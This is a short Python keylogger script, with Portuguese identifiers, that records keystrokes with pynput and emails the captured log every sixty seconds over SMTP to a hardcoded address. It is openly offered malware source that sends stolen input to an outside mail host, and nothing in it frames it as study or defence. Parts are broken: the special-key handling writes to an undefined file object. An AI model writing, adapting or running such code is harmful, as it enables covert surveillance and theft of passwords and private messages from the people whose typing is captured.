from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

EMAIL_ORIGEM = "rolejec767@gogoanim.com"
EMAIL_DESTINO = "rolejec767@gogoanim.com"
SENHA_EMAIL = "123"

def enviar_email():
	global log
	if log:
		msg = MIMEText(log)
		msg['SUBJECT'] = "Dados capturados pelo keylogger"
		msg['From'] = EMAIL_ORIGEM
		msg['To'] = EMAIL_DESTINO
	try:
		server = smtplib.SMTP("smtp.gmail.com", 587)
		server.starttls()
		server.login(EMAIL_ORIGEM, SENHA_EMAIL)
		server.send_message(msg)
		server.quit()
	except Exception as e:
		print("Erro ao enviar", e)
	
	log = ""
	
	Timer(60, enviar_email).start()
	
def on_press(key):
	global log
	try:
		log+= key.char
	except AttributeError:
		if key == keyboard.Key.space:
			f.write(" ")
		elif key == keyboard.Key.enter:
			f.write("\n")
		elif key == keyboard.Key.backspace:
			f.write("[<]")
		else: 
			pass
			
with keyboard.Listener(on_press=on_press) as listener:
	enviar_email()
	listener.join()

